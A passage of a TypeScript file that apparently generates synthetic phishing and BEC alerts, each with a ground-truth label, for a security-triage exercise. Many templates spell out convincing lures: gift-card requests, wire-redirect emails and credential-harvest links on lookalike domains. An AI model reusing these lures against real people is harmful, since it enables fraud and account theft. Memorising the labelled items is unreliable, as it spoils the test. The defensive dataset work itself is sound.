Thank you for confirming receipt of Invoice #441${idx}. Please note that our treasury team moved our US receivable clearing from Silicon Valley Commercial to Citibank NA New York this month.
Confirm by email once AP has updated our beneficiary routing so we can release the countersigned statement of work.`,
    }),
  },
  // 40. Executive Gift Card / Contractor Reimbursement — No Links
  {
    type: 'email',
    category: 'BEC No-Link Executive Spoof',
    difficulty: 'hard',
    severity: 'Medium',
    groundTruth: 'true_positive',
    source: 'Mimecast Secure Email',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `Client Appreciation Expense Request (${user})`,
      rawContent: `From: Marcus Vance <mvance.ceo@outlook.com>
Reply-To: mvance.ceo@outlook.com
To: ${user}@sentinelcorp.com
Subject: Favor needed before client dinner tonight
Authentication-Results: spf=pass dkim=pass dmarc=pass

Hey ${user.split('.')[0]},
I'm boarding a flight to Chicago for our enterprise partner summit and my corporate Amex is temporarily locked due to travel alerts. Can you purchase six $500 digital client vouchers right now and email me the redemption codes for the partner table? I will sign the expense reimbursement (#EXP-${idx}) right when we land.`,
    }),
  },
  // 41. Board Counsel Escrow Verification — Zero Links
  {
    type: 'email',
    category: 'BEC No-Link Wire Spoof',
    difficulty: 'hard',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'Proofpoint Email Security',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `Closing Escrow Instruction Check (${user})`,
      rawContent: `From: Claire Sterling <c.sterling@sterling-llp-advisors.com>
Reply-To: c.sterling@sterling-llp-advisors.com
To: ${user}@sentinelcorp.com
Subject: Confidential Closing Disbursement — Series C Extension #${idx}
Authentication-Results: spf=pass dkim=pass dmarc=pass

Hi ${user.split('.')[0]},
Per Dana Chen's instruction on yesterday's steering call, please hold the previously issued wire instructions and reply to confirm your bank cutoff time today so we can transmit the amended escrow beneficiary IBAN directly by email.`,
    }),
  },

  // --- 2. Spear-Phishing With Clean Grammar & Zero Obvious Signals (3 Hard TP) ---
  // 42. Targeted DocuSign NDA Lure (Preserved for alerts.test.ts!)
  {
    type: 'email',
    category: 'Spear-Phishing Clean Grammar',
    difficulty: 'hard',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'Proofpoint Email Security',
    build: (idx, user, dept, _ip, _ts) => ({
      title: `Targeted DocuSign ${dept} Agreement Review`,
      rawContent: `From: DocuSign Envelope Service <notify@docusign-portal-docs.com>
Reply-To: legal-review@docusign-portal-docs.com
To: ${user}@sentinelcorp.com
Subject: ${dept} Q4 NDA Amendment — Signature requested by Legal
Authentication-Results: spf=pass dkim=pass dmarc=none

Hi ${user.split('.')[0]},
General Counsel requested your review on the updated ${dept} NDA (Ref #DS-${4200 + idx}).
Please sign in with your corporate credentials to view the document:
https://docusign-portal-docs.com/view/nda-${idx}`,
    }),
  },
  // 43. Personalized Vendor SOC 2 Trust Portal Review — Clean Prose, SPF/DKIM Pass
  {
    type: 'email',
    category: 'Spear-Phishing Clean Grammar',
    difficulty: 'hard',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, dept, _ip, _ts) => ({
      title: `${dept} SOC 2 Type II Bridge Letter Access (${user})`,
      rawContent: `From: Elena Rostova <elena.rostova@vanta-trust-portal.co>
Reply-To: elena.rostova@vanta-trust-portal.co
To: ${user}@sentinelcorp.com
Subject: SentinelCorp Annual ${dept} Vendor Security Questionnaire (#VT-${idx})
Authentication-Results: spf=pass dkim=pass dmarc=pass

Hi ${user.split('.')[0]},
Following up on our procurement call Tuesday, our external auditors uploaded the signed 2026 SOC 2 Type II bridge letter and penetration test attestation.
You can authenticate with your corporate Microsoft account to download the packet:
https://vanta-trust-portal.co/packets/sentinelcorp-${idx}`,
    }),
  },
  // 44. Personalized Legal Counsel Trademark Notice — Clean Prose, SPF/DKIM Pass
  {
    type: 'email',
    category: 'Spear-Phishing Clean Grammar',
    difficulty: 'hard',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'Mimecast Secure Email',
    build: (idx, user, dept, _ip, _ts) => ({
      title: `Counsel Document Exchange Notice for ${dept}`,
      rawContent: `From: Daniel Hartman <dhartman@hartman-llp-counsel.com>
Reply-To: dhartman@hartman-llp-counsel.com
To: ${user}@sentinelcorp.com
Subject: Confidential Licensing Exhibit — ${dept} Review (#HLP-${idx})
Authentication-Results: spf=pass dkim=pass dmarc=pass

Dear ${user.split('.')[0]},
Please find the redlined licensing exhibit referenced during yesterday's supplier review. For confidentiality tracking, access requires SSO validation on our client portal:
https://hartman-llp-counsel.com/exhibits/sentinel-${idx}`,
    }),
  },

  // --- 3. Credential Harvesting on Legitimate-Looking Domains (3 Hard TP) ---
  // 45. Cloud CDN Static Storage Hosting Cloned Login Page
  {
    type: 'email',
    category: 'Legit-Domain Credential Harvest',
    difficulty: 'hard',
    severity: 'Critical',
    groundTruth: 'true_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, dept, _ip, _ts) => ({
      title: `Shared Azure Blob Document Requiring Sign-In (${user})`,
      rawContent: `From: SharePoint File Delivery <share@microsoft-notify-service.com>
Reply-To: share@microsoft-notify-service.com
To: ${user}@sentinelcorp.com
Subject: ${dept} Board Compensation Deck shared via Cloud Storage (#AZ-${idx})
Authentication-Results: spf=pass dkim=pass dmarc=pass

A protected PDF deck was shared with ${user}@sentinelcorp.com.
Sign in via the Microsoft verification portal to decrypt:
https://sentineldocs.blob.core.windows.net/auth/sso-viewer.html?email=${user}@sentinelcorp.com`,
    }),
  },
  // 46. Compromised Partner Domain Hosting Cloned M365 Login
  {
    type: 'email',
    category: 'Legit-Domain Credential Harvest',
    difficulty: 'hard',
    severity: 'Critical',
    groundTruth: 'true_positive',
    source: 'Proofpoint Email Security',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `Partner Billing Portal Re-Auth Request (${user})`,
      rawContent: `From: Accounts Receivable <ar@pacificfreightlogistics.com>
Reply-To: ar@pacificfreightlogistics.com
To: ${user}@sentinelcorp.com
Subject: Remittance Statement #PF-${9100 + idx} Ready for Review
Authentication-Results: spf=pass dkim=pass dmarc=pass

Dear SentinelCorp Accounts Payable,
Please sign in using your Microsoft 365 email credentials to view our updated quarterly freight statement:
https://pacificfreightlogistics.com/wp-content/uploads/m365-sso/index.html?u=${user}`,
    }),
  },
  // 47. Legitimate Cloudflare Pages / Workers Hosting AiTM Proxy
  {
    type: 'url_click',
    category: 'Legit-Domain Credential Harvest',
    difficulty: 'hard',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'Zscaler Secure Web Gateway',
    build: (idx, user, dept, ip, ts) => ({
      title: `Credentials Submitted on Cloud Workers URL (${user})`,
      rawContent: `Web Proxy Alert: Corporate SSO username and session cookie POSTed to serverless worker domain
Target-User: ${user}@sentinelcorp.com
Department: ${dept}
Timestamp: ${ts}
Clicked URL: https://sentinelcorp-sso-auth.pages.dev/common/oauth2/authorize?state=${idx}
TLS Cert: Valid Let's Encrypt / Cloudflare Universal SSL
Origin Relay IP: ${ip}`,
    }),
  },

  // --- 4. Compromised Internal Account Emails (3 Hard TP) ---
  // 48. Compromised Internal Employee Sending Hidden-BCC Bonus Lure + Inbox Rule
  {
    type: 'email',
    category: 'Compromised Internal Account',
    difficulty: 'hard',
    severity: 'Critical',
    groundTruth: 'true_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, dept, ip, ts) => ({
      title: `Unusual Internal Broadcast From ${user} Mailbox`,
      rawContent: `From: ${user} <${user}@sentinelcorp.com>
Reply-To: ${user}@sentinelcorp.com
To: ${dept.toLowerCase().replace(' ', '')}-dl@sentinelcorp.com
Subject: Updated Q4 ${dept} Bonus Schedule — Confidential
Authentication-Results: spf=pass dkim=pass dmarc=pass
X-Sentinel-Telemetry: Sent to 42 recipients via BCC at ${ts} from session IP ${ip}; New-InboxRule created hiding replies containing "phish" or "hacked".

Please review the revised bonus allocation table by signing in with your corporate session here:
https://sentinelcorp-benefits-review.workers.dev/bonus-${idx}`,
    }),
  },
  // 49. Compromised Internal IT Helpdesk Sending External S3 Reset Page
  {
    type: 'email',
    category: 'Compromised Internal Account',
    difficulty: 'hard',
    severity: 'Critical',
    groundTruth: 'true_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, _dept, ip, _ts) => ({
      title: `Internal IT Account Sending External S3 MFA Page`,
      rawContent: `From: IT Service Desk <helpdesk-bot@sentinelcorp.com>
Reply-To: helpdesk-bot@sentinelcorp.com
To: ${user}@sentinelcorp.com
Subject: VPN Certificate Renewal Required Today (#SD-${idx})
Authentication-Results: spf=pass dkim=pass dmarc=pass
X-Sentinel-Session-Origin: Sender authenticated via legacy POP3/SMTP from ${ip}

All engineering staff must re-authenticate their VPN token using the temporary migration page:
https://sentinelcorp-vpn-migration.s3.amazonaws.com/token-sync.html`,
    }),
  },
  // 50. Compromised Internal Finance Thread Reply Hijack
  {
    type: 'email',
    category: 'Compromised Internal Account',
    difficulty: 'hard',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'Proofpoint Email Security',
    build: (idx, user, _dept, ip, _ts) => ({
      title: `Internal Finance Thread Remittance Amendment (${user})`,
      rawContent: `From: ${user} <${user}@sentinelcorp.com>
Reply-To: ${user}@sentinelcorp.com
To: ap-approvals@sentinelcorp.com
Subject: Re: [EXT] Q4 Cloud Spend Settlement #INV-${600 + idx}
Authentication-Results: spf=pass dkim=pass dmarc=pass
X-Identity-Context: Preceded by anomalous OAuth token sign-in from ${ip} and mailbox delegate rule added.

Team, disregard the previous wire sheet attached on Tuesday. Use this updated beneficiary sheet at https://drive-shared-docs.vercel.app/ap-${idx}.html instead and expedite payment today.`,
    }),
  },

  // --- 5. Urgent/Scary False-Positive Traps: Marketing, HR, Security Notifications (8 Hard FP) ---
  // 51. CloudSec Weekly Newsletter With Scary Phishing Keywords (Preserved)
  {
    type: 'email',
    category: 'Security Newsletter',
    difficulty: 'hard',
    severity: 'Medium',
    groundTruth: 'false_positive',
    source: 'Proofpoint Email Security',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `Threat Digest Newsletter flagged for phishing keywords`,
      rawContent: `From: CloudSec Weekly <digest@cloudsecweekly.org>
Reply-To: digest@cloudsecweekly.org
To: ${user}@sentinelcorp.com
Subject: Urgent lessons from recent phishing & password reset attacks (#${idx})
Authentication-Results: spf=pass dkim=pass dmarc=pass

Welcome to CloudSec Weekly.
This issue breaks down how attackers craft urgent account suspended lures and credential harvesting kits.
Read the full report: https://cloudsecweekly.org/issues/${202600 + idx}`,
    }),
  },
  // 52. Legitimate HR Mandatory Benefits Enrollment Deadline (Urgent Language, FP)
  {
    type: 'email',
    category: 'HR Mandatory Notice',
    difficulty: 'hard',
    severity: 'Medium',
    groundTruth: 'false_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `HR Open Enrollment Final Deadline Warning (${user})`,
      rawContent: `From: SentinelCorp People Ops <benefits@sentinelcorp.com>
Reply-To: benefits@sentinelcorp.com
To: ${user}@sentinelcorp.com
Subject: FINAL REMINDER: Action Required Within 24 Hours or Medical Coverage Defaults (#HR-${idx})
Authentication-Results: spf=pass dkim=pass dmarc=pass

Hi ${user.split('.')[0]},
Open enrollment closes tomorrow at 5:00 PM PT. If you fail to verify your dependents and tax elections immediately, your current plan will auto-default for 2027.
Log in directly via our corporate Workday portal: https://wd5.myworkday.com/sentinelcorp/benefits`,
    }),
  },
  // 53. Legitimate Security Operations Urgent Credential Rotation (Urgent Language, FP)
  {
    type: 'email',
    category: 'Internal Security Notice',
    difficulty: 'hard',
    severity: 'Medium',
    groundTruth: 'false_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `SecOps Urgent Password Rotation Bulletin (${user})`,
      rawContent: `From: SentinelCorp Security Operations <secops@sentinelcorp.com>
Reply-To: secops@sentinelcorp.com
To: ${user}@sentinelcorp.com
Subject: CRITICAL SECURITY ALERT: Immediate API Key & SSO Rotation Required Today (#SEC-${idx})
Authentication-Results: spf=pass dkim=pass dmarc=pass

Following CVE-2026-1044 vendor disclosure, all staff must rotate developer tokens before 18:00 UTC today.
Never share your password by email—only use our internal SSO portal: https://sso.sentinelcorp.com/rotate-keys`,
    }),
  },
  // 54. Legitimate SaaS Billing Urgent Suspension Warning (Stripe, Scary Language, FP)
  {
    type: 'email',
    category: 'Vendor Billing Notice',
    difficulty: 'hard',
    severity: 'Medium',
    groundTruth: 'false_positive',
    source: 'Proofpoint Email Security',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `Urgent Stripe Billing Renewal Notice (${user})`,
      rawContent: `From: Stripe Billing <billing@stripe.com>
Reply-To: support@stripe.com
To: ${user}@sentinelcorp.com
Subject: URGENT: Payment Failed — Your production API billing will suspend in 48 hours (#INV-${idx})
Authentication-Results: spf=pass dkim=pass dmarc=pass

Your corporate card ending in 4019 declined on invoice #ST-${8800 + idx}. To prevent service interruption, have your finance owner update payment details inside your verified Stripe dashboard at https://dashboard.stripe.com/settings/billing`,
    }),
  },
  // 55. Legitimate Legal/Compliance Overdue Training Warning (Urgent Language, FP)
  {
    type: 'email',
    category: 'Compliance Notice',
    difficulty: 'hard',
    severity: 'Medium',
    groundTruth: 'false_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, dept, _ip, _ts) => ({
      title: `Overdue SOC2 Security Compliance Warning (${user})`,
      rawContent: `From: Ethics & Compliance <compliance@sentinelcorp.com>
Reply-To: compliance@sentinelcorp.com
To: ${user}@sentinelcorp.com
Subject: OVERDUE NOTICE: Mandatory Annual Security Sign-Off Required Immediately (${dept} #${idx})
Authentication-Results: spf=pass dkim=pass dmarc=pass

Your annual SOC 2 data-handling attestation is past due. Accounts without completion by Friday will have production console access paused per audit policy.
Complete your module inside SentinelCorp Learning: https://learn.sentinelcorp.com/compliance/soc2`,
    }),
  },
  // 56. Legitimate Marketing Webinar Urgent Last-Chance Email (FP)
  {
    type: 'email',
    category: 'Marketing Newsletter',
    difficulty: 'hard',
    severity: 'Low',
    groundTruth: 'false_positive',
    source: 'Proofpoint Email Security',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `Marketing Campaign Urgent Countdown Flagged (${user})`,
      rawContent: `From: AWS Summit Team <marketing@email.awscloud.com>
Reply-To: noreply@email.awscloud.com
To: ${user}@sentinelcorp.com
Subject: LAST CHANCE: Verify your badge registration within 24 hours before spots expire (#${idx})
Authentication-Results: spf=pass dkim=pass dmarc=pass

Claim your complimentary enterprise pass before registration locks tomorrow.
Confirm your seat on the official AWS portal: https://aws.amazon.com/events/summits/`,
    }),
  },
  // 57. Legitimate Security Documentation / Auth Guide Click (Preserved from #15, cleaned title)
  {
    type: 'url_click',
    category: 'Developer Documentation',
    difficulty: 'hard',
    severity: 'Medium',
    groundTruth: 'false_positive',
    source: 'Zscaler Secure Web Gateway',
    build: (idx, user, dept, _ip, ts) => ({
      title: `Security Awareness Training or Internal Portal Click (${user})`,
      rawContent: `Web Proxy Log: External redirect followed by ${user}
Target-User: ${user}@sentinelcorp.com
Department: ${dept}
Timestamp: ${ts}
Clicked URL: https://docs.github.com/en/authentication/securing-your-account-${idx}
Category: Software Documentation · Allowed`,
    }),
  },
  // 58. Legitimate Post-OS-Upgrade Browser Fingerprint Alert (FP)
  {
    type: 'login_anomaly',
    category: 'Device Upgrade Telemetry',
    difficulty: 'hard',
    severity: 'Medium',
    groundTruth: 'false_positive',
    source: 'Okta Identity Threat Protection',
    build: (idx, user, _dept, _ip, ts) => ({
      title: `Unrecognized Browser Agent After macOS Update (${user})`,
      rawContent: `Event: New user-agent & cleared session token triggered suspicious login alert
Target-User: ${user}@sentinelcorp.com
Timestamp: ${ts}
Source IP: ${CORP_IPS[idx % CORP_IPS.length]} (San Francisco HQ)
MFA Verification: Hardware YubiKey FIDO2 Pass
Device Context: SentinelCorp MDM Serial C02XK${idx} · macOS upgraded 20 min ago`,
    }),
  },

  // --- 6. Malformed / Multi-Language Alerts & Emails (6 Hard: 4 TP / 2 FP or 2 TP / 4 FP -> 2 TP + 4 FP so Hard = 16 TP / 12 FP!) ---
  // 59. Spanish BEC Bank Change With Broken MIME Header (Hard TP)
  {
    type: 'email',
    category: 'Multilingual BEC',
    difficulty: 'hard',
    severity: 'High',
    groundTruth: 'true_positive',
    source: 'Mimecast Secure Email',
    build: (idx, user, _dept, ip, _ts) => ({
      title: `Spanish Remittance Change Request With MIME Artifacts (${user})`,
      rawContent: `From: Facturacion Proveedores <cobros@facturacion-proveedores-es.com>
Reply-To: tesoreria@proton-billing-es.top
To: ${user}@sentinelcorp.com
Subject: =?UTF-8?B?VVJHRU5URTogQWN0dWFsaXphY2nDs24gZGUgY3VlbnRhIGJhbmNhcmlh?= (#ES-${idx})
Content-Type: text/plain; charset="utf-8"
Content-Transfer-Encoding: quoted-printable
Authentication-Results: spf=softfail (sender IP ${ip}) dkim=none dmarc=fail

Estimado equipo,=20
Por auditor=C3=ADa interna, necesitamos actualizar hoy mismo nuestra cuenta bancaria para el pago de la factura pendiente antes de las 16:00. Por favor confirme por este correo para enviar el nuevo certificado IBAN.`,
    }),
  },
  // 60. German Microsoft Credential Lure With Broken Encoding (Hard TP)
  {
    type: 'email',
    category: 'Multilingual Phishing',
    difficulty: 'hard',
    severity: 'Critical',
    groundTruth: 'true_positive',
    source: 'Proofpoint Email Security',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `German Mailbox Expiry Notice With Encoding Artifacts (${user})`,
      rawContent: `From: Microsoft Kontoschutz <sicherheit@m365-k0nto-pruefung.de>
Reply-To: verify@m365-k0nto-pruefung.de
To: ${user}@sentinelcorp.com
Subject: Wichtig: Ihre Microsoft-Anmeldung lÃ¤uft heute ab (#DE-${idx})
Authentication-Results: spf=fail dkim=fail dmarc=fail
MIME-Version: 1.0
--Boundary_Broken_7781

Sehr geehrte(r) ${user}, Ihr Postfach wird in 4 Stunden gesperrt. BestÃ¤tigen Sie Ihr Kennwort sofort unter https://m365-k0nto-pruefung.de/anmelden?u=${user}`,
    }),
  },
  // 61. Legitimate French Legal Privacy Policy Update With MIME Quoted-Printable (Hard FP)
  {
    type: 'email',
    category: 'Multilingual Corporate Notice',
    difficulty: 'hard',
    severity: 'Low',
    groundTruth: 'false_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `French Partner GDPR Notice With Quoted-Printable Headers (${user})`,
      rawContent: `From: Cabinet Moreau DPO <dpo@moreau-avocats.fr>
Reply-To: dpo@moreau-avocats.fr
To: ${user}@sentinelcorp.com
Subject: =?UTF-8?Q?Mise_=C3=A0_jour_annuelle_RGPD_-_Aucun_paiement_requis?= (#FR-${idx})
Content-Transfer-Encoding: quoted-printable
Authentication-Results: spf=pass dkim=pass dmarc=pass

Bonjour,=20
Veuillez trouver la mise =C3=A0 jour annuelle de notre politique de confidentialit=C3=A9 RGPD sur notre site officiel: https://www.moreau-avocats.fr/rgpd-2026 . Aucune action ni connexion n'est requise.`,
    }),
  },
  // 62. Legitimate Japanese Vendor Maintenance Alert With UTF-8 Header (Hard FP)
  {
    type: 'email',
    category: 'Multilingual Vendor Notice',
    difficulty: 'hard',
    severity: 'Low',
    groundTruth: 'false_positive',
    source: 'Proofpoint Email Security',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `Japanese Cloud Vendor Scheduled Maintenance Memo (${user})`,
      rawContent: `From: Tokyo Cloud Support <support@sakura-cloud.jp>
Reply-To: support@sakura-cloud.jp
To: ${user}@sentinelcorp.com
Subject: 【定期メンテナンスのお知らせ】東京リージョン基盤更新 (#JP-${idx})
Authentication-Results: spf=pass dkim=pass dmarc=pass

お客様各位
2026年12月20日 02:00-04:00 JST に計画メンテナンスを実施いたします。パスワード入力や再認証は不要です。詳細は公式ステータスページをご確認ください: https://status.sakura-cloud.jp/maintenance/${idx}`,
    }),
  },
  // 63. Legitimate Malformed Bilingual EMEA HR Payroll Calendar Notice (Hard FP)
  {
    type: 'email',
    category: 'Malformed Internal Memo',
    difficulty: 'hard',
    severity: 'Low',
    groundTruth: 'false_positive',
    source: 'M365 Defender Mail Gateway',
    build: (idx, user, _dept, _ip, _ts) => ({
      title: `Bilingual EMEA Payroll Schedule With Raw MIME Artifacts (${user})`,
      rawContent: `From: EMEA People Operations <hr-emea@sentinelcorp.com>
Reply-To: hr-emea@sentinelcorp.com
To: ${user}@sentinelcorp.com
Subject: Holiday Cut-Off Dates / Feiertagsregelung Dezember (#HR-EU-${idx})
Content-Transfer-Encoding: quoted-printable
Authentication-Results: spf=pass dkim=pass dmarc=pass
--=_Part_19283_Malformed_Boundary

Dear team / Liebe Kolleginnen und Kollegen,=20
Due to year-end bank holidays, December expense claims must be submitted in Workday (https://wd5.myworkday.com/sentinelcorp) by December 18th.=20
No action is needed for direct deposit accounts already on file.`,
    }),
  },
  // 64. Legitimate Raw Syslog / Proxy Truncated Alert for Corporate CDN Asset (Hard FP)
  {
    type: 'url_click',
    category: 'Malformed Proxy Telemetry',
    difficulty: 'hard',
    severity: 'Medium',
    groundTruth: 'false_positive',
    source: 'Zscaler Secure Web Gateway',
    build: (idx, user, dept, _ip, ts) => ({
      title: `Truncated Proxy Event on Approved Internal Portal (${user})`,
      rawContent: `CEF:0|Zscaler|NSSWeblog|5.0|Allowed|Corporate App Traffic|3|rt=${ts} suser=${user}@sentinelcorp.com request=https://portal.sentinelcorp.com/sso/callback?code=auth_${idx}&dept=${encodeURIComponent(dept)} msg=MIME_TRUNCATED_HEADER_LEN_4096 status=200 cat=Corporate_Intranet`,
    }),
  },
];

export const ALERT_TEMPLATE_COUNT = ALERT_TEMPLATES.length;

export function generateSampleAlerts(count = 120): SecurityAlert[] {
  const safeCount = Math.max(50, Math.min(200, Math.round(count)));
  const nowMs = Date.now();
  const alerts: SecurityAlert[] = [];

  for (let i = 0; i < safeCount; i += 1) {
    const template = ALERT_TEMPLATES[i % ALERT_TEMPLATES.length];
    const user = USERS[i % USERS.length];
    const dept = DEPTS[i % DEPTS.length];
    const ip = EXT_IPS[i % EXT_IPS.length];
    const timestamp = new Date(nowMs - i * 7 * 60 * 1000).toISOString();
    const { title, rawContent } = template.build(i + 1, user, dept, ip, timestamp);

    alerts.push({
      id: `ALT-${String(1001 + i)}`,
      title,
      type: template.type,
      category: template.category,
      difficulty: template.difficulty,
      source: template.source,
      timestamp,
      severity: template.severity,
      rawContent,
      entities: extractEntities(rawContent),
      groundTruth: template.groundTruth,
      triageDisposition: 'pending',
    });
  }

  return alerts;
}
